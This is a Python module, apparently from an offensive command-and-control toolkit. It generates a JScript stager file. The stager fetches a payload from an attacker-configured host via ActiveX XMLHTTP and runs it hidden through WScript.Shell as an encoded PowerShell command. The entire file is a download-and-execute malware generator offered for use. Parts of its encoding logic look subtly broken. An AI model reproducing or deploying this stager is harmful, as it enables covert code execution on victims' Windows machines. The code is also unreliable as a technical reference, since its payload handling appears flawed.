"""
JavaScript Generator — Generate JavaScript payloads
"""

import os
import base64
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class JSConfig(StagerConfig):
    """JavaScript configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 80
    use_activex: bool = True
    use_wscript: bool = True


class JavaScriptGenerator:
    """
    Generate JavaScript payloads
    
    Methods:
    - JScript stager
    - ActiveX XMLHTTP
    - WScript.Shell
    """
    
    def __init__(self, config: Optional[JSConfig] = None):
        self.config = config or JSConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[JSConfig] = None) -> Tuple[str, str]:
        """
        Generate a JavaScript payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        return self._generate_js()
    
    def _generate_js(self) -> Tuple[str, str]:
        """Generate JavaScript payload"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        url = f"http://{lhost}:{lport}/beacon/stager"
        
        code = f'''
var x = new ActiveXObject("Msxml2.XMLHTTP");
x.open("GET", "{url}", false);
x.send();

var payload = new VBArray(x.responseBody).toArray();
var buf = new Uint8Array(payload);
var sc = [];

for (var i = 0; i < buf.length; i++) {{
    sc.push(buf[i]);
}}

var shellcode = new Uint8Array(sc);
var proc = new ActiveXObject("WScript.Shell");
proc.Run("powershell -e " + btoa(String.fromCharCode.apply(null, shellcode)), 0, true);
'''
        filename = "stager.js"
        filepath = os.path.join(self.config.output_dir, filename)
        with open(filepath, 'w') as f:
            f.write(code)
        
        return filename, code
